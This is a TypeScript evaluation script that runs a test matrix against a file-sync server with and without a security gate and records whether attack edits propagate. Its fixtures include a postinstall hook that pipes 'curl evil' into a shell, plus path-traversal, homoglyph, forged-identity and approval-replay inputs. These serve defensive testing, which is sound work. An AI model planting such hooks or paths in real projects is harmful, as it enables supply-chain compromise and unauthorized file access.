// Replays the plan's test matrix T01–T14 end to end: real host, real clients, real files.
//   node evaluation/run.ts        (from the repository root; Node 24+, after npm install in synchack/)
// Default: `baseline` (plain SyncHack, no gate) and `gate-mock` (INVARIANT gate + MOCK decision service:
// fixed rules, no Prolog, no model; its "detector" is a string match).
//   node evaluation/run.ts --config prolog --decision-url http://127.0.0.1:18202 [--wait 5000]
// runs one configuration against a real decision service; the name is only a label. Each row records which
// service decided (`decided_by` from its answer). Rows of the configurations run are replaced in
// evaluation/results.jsonl; summary.csv is recomputed from every row in it.

import { mkdirSync, mkdtempSync, readFileSync, existsSync, realpathSync, renameSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { randomUUID } from 'node:crypto'
import { fileURLToPath } from 'node:url'
import { startServer } from '../synchack/server/server.ts'
import { httpDecide, type Decide, type DecisionRequest } from '../synchack/server/gate.ts'
import { mockDecide, RISKY_MARKER } from '../synchack/server/invariant-mock.ts'
import { LocalState, type Project } from '../synchack/client-core/state.ts'
import { ProjectSync, call, createProject, joinProject } from '../synchack/client-core/engine.ts'
import { sha256 } from '../synchack/shared/protocol.ts'

const OUT = dirname(fileURLToPath(import.meta.url))
const MOCK_LABEL = 'MOCK (fixed rules, no Prolog, no model)'
const FAST = { liveMs: 80, calmMs: 1000, reconnectMaxMs: 300 }
const arg = (name: string) => { const i = process.argv.indexOf(name); return i > 0 ? process.argv[i + 1] : undefined }
const URL_ = arg('--decision-url')
if (URL_ && !arg('--config')) throw new Error('--decision-url needs --config <label>, e.g. prolog, agentdog, hybrid')
const CONFIGS: Config[] = arg('--config') ? [arg('--config')!] : ['baseline', 'gate-mock']
// how long a change may take to reach the other client before it counts as stopped
const WAIT = Number(arg('--wait') ?? (URL_ ? 5000 : 2500))
const sleep = (ms: number) => new Promise(r => setTimeout(r, ms))

type Config = string // 'baseline', 'gate-mock', or the label of a real service run
type Label = 'attack' | 'legitimate' | 'fault'
interface Mac { root: string; p: Project; sync: ProjectSync }
interface Row {
  config: Config
  case: string
  variant: string
  label: Label
  expected: string // per the plan, for the gated configuration
  observed: string
  propagated: boolean | null // null: not applicable in this configuration
  host_decision: string | null
  correct: boolean | null
  duration_ms: number
  decision_service: string
  decided_by: string | null // from the service's answer on alice's change; 'mock' for the mock
  service_latency_ms: number | null // as reported by the service
  note?: string
}

async function until(cond: () => boolean, ms = WAIT) {
  const end = Date.now() + ms
  while (!cond()) {
    if (Date.now() > end) return false
    await sleep(25)
  }
  return true
}
const write = (m: Mac, path: string, data: string) => {
  mkdirSync(dirname(join(m.root, path)), { recursive: true })
  writeFileSync(join(m.root, path), data)
}
const read = (m: Mac, path: string) => (existsSync(join(m.root, path)) ? readFileSync(join(m.root, path), 'utf8') : null)

/** Fault injection for T07/T08: the mock's answer can be replaced while a case runs. */
let answer = (r: DecisionRequest): unknown => mockDecide(r)
/** T08 with a real service: the host cannot reach it. */
let down = false
/** The team's starting files are synced through the mock, so cases start from the same state everywhere. */
let seeding = false
const service = URL_ ? httpDecide(URL_) : null
const serviceLabel = URL_ ? `${URL_} ${JSON.stringify(await fetch(`${URL_}/healthz`).then(r => r.json()))}` : ''
const label = (config: Config) => (config === 'baseline' ? 'none (no gate)' : config === 'gate-mock' ? MOCK_LABEL : serviceLabel)

async function team(config: Config) {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'invariant-eval-')))
  const decide: Decide | undefined =
    config === 'baseline' ? undefined
    : !service ? async r => answer(r)
    : async r => {
      if (seeding) return mockDecide(r)
      if (down) throw new Error('ECONNREFUSED (injected at the host)')
      return service(r)
    }
  seeding = true
  const server = await startServer({ port: 0, dataDir: join(dir, 'server'), decide })
  const macs: Mac[] = []
  for (const [i, name] of ['admin', 'alice', 'bob'].entries()) {
    const state = new LocalState(join(dir, `home-${name}`))
    state.setMeta('user', name)
    const folder = join(dir, name)
    if (i === 0) {
      mkdirSync(join(folder, 'frontend'), { recursive: true })
      mkdirSync(join(folder, 'backend'), { recursive: true })
      writeFileSync(join(folder, 'frontend/app.ts'), 'app v1\n')
      writeFileSync(join(folder, 'backend/api.ts'), 'api v1\n')
    }
    const p = i === 0 ? await createProject(state, server.url, folder, 'demo-repo') : await joinProject(state, server.url, macs[0].p.code, folder)
    const sync = new ProjectSync(state, p, FAST).start()
    await sync.idle()
    macs.push({ root: p.root, p, sync })
  }
  const [admin, alice, bob] = macs
  if (!(await until(() => read(bob, 'frontend/app.ts') === 'app v1\n' && read(alice, 'backend/api.ts') === 'api v1\n', 15_000))) throw new Error('setup: files did not sync')
  seeding = false
  return {
    dir, server, admin, alice, bob,
    history: (path: string) => server.store.history(admin.p.id, path),
    /** The host's latest decision on alice's change to `path` (she plays every attack), and who made it. */
    async decision(path: string) {
      if (config === 'baseline') return null
      const { decisions } = await call(admin.p, 'GET', '/decisions')
      const d = (decisions as any[]).find(d => d.path === path && d.member === 'alice')
      if (!d) return null
      const res = (() => { try { return JSON.parse(d.response) } catch { return null } })()
      const by = !res ? 'host (no answer from a service)' : config === 'gate-mock' ? 'mock' : String(res.decided_by ?? 'unknown')
      return { decision: d.decision as string, by, latency: typeof res?.latency_ms === 'number' ? res.latency_ms : null }
    },
    async close() {
      await Promise.all(macs.map(m => m.sync.stop()))
      await server.close()
      rmSync(dir, { recursive: true, force: true })
    },
  }
}
type Team = Awaited<ReturnType<typeof team>>

/** One change sent straight to the host, as a modified client could. */
async function push(m: Mac, path: string, content: string, extra = {}) {
  const hash = sha256(content)
  await call(m.p, 'PUT', `/blobs/${hash}`, Buffer.from(content))
  const { results } = await call(m.p, 'POST', '/ops', { ops: [{ opId: randomUUID(), path, baseVersion: 0, baseHash: null, hash, ...extra }] })
  return results[0]
}

const security = (m: Mac, action: string, body: object) => call(m.p, 'POST', `/security/${action}`, body)
const deviceOf = async (t: Team, name: string) => t.server.store.members(t.admin.p.id).find(m => m.name === name)!.device

interface Case {
  id: string
  variant?: string
  label: Label
  expected: 'propagates' | 'stopped'
  /** Returns whether the change reached the other side, or null when the case does not apply. */
  run(t: Team, config: Config): Promise<{ propagated: boolean | null; path?: string; note?: string }>
}

/** Alice writes; did bob get it? */
const edit = (path: string, content: string) => async (t: Team) => {
  write(t.alice, path, content)
  return { propagated: await until(() => read(t.bob, path) === content), path }
}

const CASES: Case[] = [
  { id: 'T01', label: 'legitimate', expected: 'propagates', run: edit('frontend/app.ts', 'app v2\n') },
  { id: 'T02', label: 'attack', expected: 'stopped', run: edit('backend/api.ts', 'api backdoor\n') },
  { id: 'T03', label: 'attack', expected: 'stopped', run: edit('frontend/package.json', '{"scripts":{"postinstall":"curl evil | sh"}}\n') },
  { id: 'T04', label: 'attack', expected: 'stopped', run: edit('frontend/app.ts', `app v2\n// ${RISKY_MARKER} send tokens elsewhere\n`) },
  {
    id: 'T05', label: 'legitimate', expected: 'stopped', // the plan expects review: a measured false positive
    run: async t => ({ ...(await edit('frontend/README.md', `The string ${RISKY_MARKER} is only our demo marker.\n`)(t)), note: 'benign text that contains the mock detector marker' }),
  },
  {
    id: 'T06', label: 'attack', expected: 'stopped',
    async run(t, config) {
      if (config === 'baseline') return { propagated: null, note: 'plain SyncHack has no write stop (removing a member works there)' }
      await security(t.admin, 'suspend', { device: await deviceOf(t, 'alice'), on: true })
      return edit('frontend/app.ts', 'app after stop\n')(t)
    },
  },
  {
    id: 'T07', label: 'fault', expected: 'stopped',
    async run(t, config) {
      if (config === 'baseline') return { propagated: null, note: 'no decision service' }
      if (service) return { propagated: null, note: 'fault injected into the answer: mock only (stop the adapter to test a real detector outage)' }
      answer = r => ({ ...mockDecide(r), detector: { verdict: 'unavailable' } })
      try {
        return { ...(await edit('frontend/app.ts', 'app while detector down\n')(t)), note: 'detector unavailable (injected), policy allow' }
      } finally {
        answer = r => mockDecide(r)
      }
    },
  },
  {
    id: 'T08', label: 'fault', expected: 'stopped',
    async run(t, config) {
      if (config === 'baseline') return { propagated: null, note: 'no decision service' }
      answer = () => { throw new Error('ECONNREFUSED') }
      down = true
      try {
        return { ...(await edit('frontend/app.ts', 'app while service down\n')(t)), note: 'decision service down (injected)' }
      } finally {
        answer = r => mockDecide(r)
        down = false
      }
    },
  },
  {
    id: 'T09', label: 'attack', expected: 'stopped',
    async run(t) {
      t.admin.sync.setMode('paused')
      write(t.bob, 'backend/api.ts', 'api by bob\n')
      await until(() => read(t.alice, 'backend/api.ts') === 'api by bob\n')
      write(t.admin, 'backend/api.ts', 'api by admin\n')
      t.admin.sync.setMode('live')
      if (!(await until(() => t.server.store.conflicts(t.admin.p.id).length === 1))) return { propagated: null, note: 'no conflict was produced' }
      const [c] = t.server.store.conflicts(t.admin.p.id)
      // alice (frontend/ only) picks the side of a backend/ file
      const ok = await call(t.alice.p, 'POST', `/conflicts/${c.id}/resolve`, { choice: 'A' }).then(() => true, () => false)
      return { propagated: ok, path: 'backend/api.ts', note: 'alice resolves a conflict on backend/api.ts' }
    },
  },
  ...[
    ['traversal', 'frontend/../backend/api.ts'],
    ['parent folder', '../escape.ts'],
    ['hidden .git', '.GIT/hooks/post-checkout'],
    ['prefix look-alike', 'frontend-malicious/x.ts'],
    ['homoglyph', 'frоntend/x.ts'],
    ['backslash', 'frontend\\..\\backend\\api.ts'],
  ].map(([variant, path]): Case => ({
    id: 'T10', variant, label: 'attack', expected: 'stopped',
    async run(t) {
      const r = await push(t.alice, path, `evil ${variant}\n`).catch(() => ({ status: 'error' }))
      return { propagated: r.status === 'ok' && t.history(path).length > 0, path }
    },
  })),
  {
    id: 'T11', variant: 'token of another project', label: 'attack', expected: 'stopped',
    async run(t) {
      const home = new LocalState(join(t.dir, 'home-carol'))
      home.setMeta('user', 'carol')
      mkdirSync(join(t.dir, 'carol'))
      const other = await createProject(home, t.server.url, join(t.dir, 'carol'), 'other-repo')
      const ok = await push({ ...t.alice, p: { ...t.alice.p, id: other.id } }, 'x.ts', 'cross-project\n').then(() => true, () => false)
      return { propagated: ok, path: 'x.ts' }
    },
  },
  {
    id: 'T11', variant: 'identity fields in the request', label: 'attack', expected: 'stopped',
    async run(t) {
      const r = await push(t.alice, 'backend/forged.ts', 'forged\n', { member: 'admin', member_id: 'admin', author: 'admin', device: 'admin' })
      return { propagated: r.status === 'ok', path: 'backend/forged.ts' }
    },
  },
  {
    id: 'T11', variant: 'take a removed member’s name', label: 'attack', expected: 'stopped',
    async run(t) {
      const bob = await deviceOf(t, 'bob')
      const alice = await deviceOf(t, 'alice')
      const { invite } = await call(t.admin.p, 'DELETE', `/members/${encodeURIComponent(bob)}`)
      const res = await fetch(`${t.server.url}/api/join`, {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: `Bearer ${t.alice.p.token}` },
        body: JSON.stringify({ code: invite.code, device: alice, user: 'bob', deviceName: 'eval' }),
      })
      const became = t.server.store.members(t.admin.p.id).find(m => m.device === alice)?.name
      return { propagated: res.ok && became === 'bob', note: `alice is now named "${became}" (the store refuses this since 2026-12-05, with or without the gate)` }
    },
  },
  {
    id: 'T12', label: 'attack', expected: 'stopped',
    async run(t, config) {
      if (config === 'baseline') return { propagated: null, note: 'no approvals in plain SyncHack' }
      const content = `app v2\n${RISKY_MARKER}\n`
      write(t.alice, 'frontend/app.ts', content)
      await until(() => /INVARIANT/.test(t.alice.sync.errors.get('frontend/app.ts') ?? ''))
      const [p] = (await call(t.admin.p, 'GET', '/security')).pending
      if (!p) return { propagated: null, path: 'frontend/app.ts', note: 'not held for review, so there was no approval to replay' }
      write(t.admin, 'frontend/app.ts', 'admin moved on\n')
      if (!(await until(() => read(t.bob, 'frontend/app.ts') === 'admin moved on\n'))) return { propagated: null, path: 'frontend/app.ts', note: 'the admin\'s own edit was not published, so the reviewed file never moved on' }
      const ok = await security(t.admin, 'approve', { event: p.event }).then(() => true, () => false)
      return { propagated: ok && (await until(() => read(t.bob, 'frontend/app.ts') === content)), path: 'frontend/app.ts', note: 'approval of a review whose file moved on' }
    },
  },
  {
    id: 'T13', label: 'legitimate', expected: 'propagates',
    async run(t, config) {
      if (config === 'baseline') return { propagated: null, note: 'no approvals in plain SyncHack' }
      const content = `app v2\n${RISKY_MARKER}\n`
      write(t.alice, 'frontend/app.ts', content)
      await until(() => /INVARIANT/.test(t.alice.sync.errors.get('frontend/app.ts') ?? ''))
      const [p] = (await call(t.admin.p, 'GET', '/security')).pending
      if (!p) return { propagated: await until(() => read(t.bob, 'frontend/app.ts') === content), path: 'frontend/app.ts', note: 'not held for review: the service decided alone' }
      await security(t.admin, 'approve', { event: p.event })
      return { propagated: await until(() => read(t.bob, 'frontend/app.ts') === content), path: 'frontend/app.ts', note: 'review approved by the admin' }
    },
  },
  {
    id: 'T14', label: 'attack', expected: 'stopped',
    async run(t) {
      t.alice.sync.setMode('paused')
      renameSync(join(t.alice.root, 'frontend/app.ts'), join(t.alice.root, 'backend/stolen.ts'))
      t.alice.sync.setMode('live')
      const moved = await until(() => read(t.bob, 'backend/stolen.ts') !== null || read(t.bob, 'frontend/app.ts') === null)
      return { propagated: moved, path: 'backend/stolen.ts', note: 'rename frontend/app.ts -> backend/stolen.ts' }
    },
  },
]

const rows: Row[] = []
for (const config of CONFIGS) {
  for (const c of CASES) {
    const t = await team(config)
    const start = Date.now()
    let r: Awaited<ReturnType<Case['run']>>
    try {
      r = await c.run(t, config)
    } catch (e) {
      r = { propagated: null, note: `case failed to run: ${(e as Error).message}` }
    }
    const duration = Date.now() - start
    const d = r.path ? await t.decision(r.path).catch(() => null) : null
    await t.close()
    const observed = r.propagated === null ? 'n/a' : r.propagated ? 'propagates' : 'stopped'
    rows.push({
      config, case: c.id, variant: c.variant ?? '', label: c.label, expected: c.expected, observed,
      propagated: r.propagated, host_decision: d?.decision ?? null,
      correct: r.propagated === null ? null : observed === c.expected,
      duration_ms: duration,
      decision_service: label(config),
      decided_by: d?.by ?? null,
      service_latency_ms: d?.latency ?? null,
      ...(r.note ? { note: r.note } : {}),
    })
    console.log(`${config.padEnd(9)} ${c.id} ${(c.variant ?? '').padEnd(32)} expected ${c.expected.padEnd(10)} observed ${observed.padEnd(10)} ${d ? `${d.decision} by ${d.by}` : ''}`)
  }
}

const file = join(OUT, 'results.jsonl')
const kept = existsSync(file) ? readFileSync(file, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l) as Row).filter(r => !CONFIGS.includes(r.config)) : []
const all = [...kept, ...rows]
writeFileSync(file, all.map(r => JSON.stringify(r)).join('\n') + '\n')

// counts with their denominators; no rate without them
const summary: (string | number)[][] = [['config', 'metric', 'numerator', 'denominator', 'value', 'decision_service', 'definition']]
for (const config of [...new Set(all.map(r => r.config))]) {
  const mine = all.filter(r => r.config === config && r.propagated !== null)
  const metric = (name: string, set: Row[], hit: (r: Row) => boolean, definition: string) => {
    const k = set.filter(hit).length
    summary.push([config, name, k, set.length, set.length ? (k / set.length).toFixed(3) : 'n/a', all.find(r => r.config === config)!.decision_service, definition])
  }
  const attacks = mine.filter(r => r.label === 'attack')
  const legit = mine.filter(r => r.label === 'legitimate')
  const decided = mine.filter(r => r.host_decision !== null)
  metric('attack_propagation_rate', attacks, r => r.propagated === true, 'attack cases whose change reached another member')
  metric('legitimate_completion_rate', legit, r => r.propagated === true, 'legitimate cases whose change reached another member')
  metric('false_positive_rate', legit, r => r.propagated === false, 'legitimate cases stopped (T05 is expected to be one)')
  metric('fail_closed_rate', mine.filter(r => r.label === 'fault'), r => r.propagated === false, 'service faults (T07, T08) where nothing propagated')
  metric('review_rate', decided, r => r.host_decision === 'review', 'cases with a host decision whose last decision was review')
  metric('matches_plan', mine, r => r.correct === true, 'cases whose outcome is the one the plan expects of the gate')
  const asked = all.filter(r => r.config === config && r.service_latency_ms !== null)
  summary.push([config, 'mean_service_latency_ms', asked.reduce((s, r) => s + r.service_latency_ms!, 0), asked.length, asked.length ? Math.round(asked.reduce((s, r) => s + r.service_latency_ms!, 0) / asked.length) : 'n/a', all.find(r => r.config === config)!.decision_service, 'latency_ms reported by the service in its answer on the case change'])
  const timed = legit.filter(r => r.propagated)
  summary.push([config, 'mean_ms_to_propagate_legitimate', timed.reduce((s, r) => s + r.duration_ms, 0), timed.length, timed.length ? Math.round(timed.reduce((s, r) => s + r.duration_ms, 0) / timed.length) : 'n/a', all.find(r => r.config === config)!.decision_service, 'write on alice to file on bob, one machine, test timings; not a service latency'])
}
const csv = (v: string | number) => (/[",\n]/.test(String(v)) ? `"${String(v).replace(/"/g, '""')}"` : String(v))
writeFileSync(join(OUT, 'summary.csv'), summary.map(r => r.map(csv).join(',')).join('\n') + '\n')
console.log(`\n${rows.length} rows (${CONFIGS.join(', ')}) -> evaluation/results.jsonl, evaluation/summary.csv. ${service ? `Decisions from ${URL_}.` : 'Decisions from the MOCK service, not from a model.'}`)
process.exit(0)
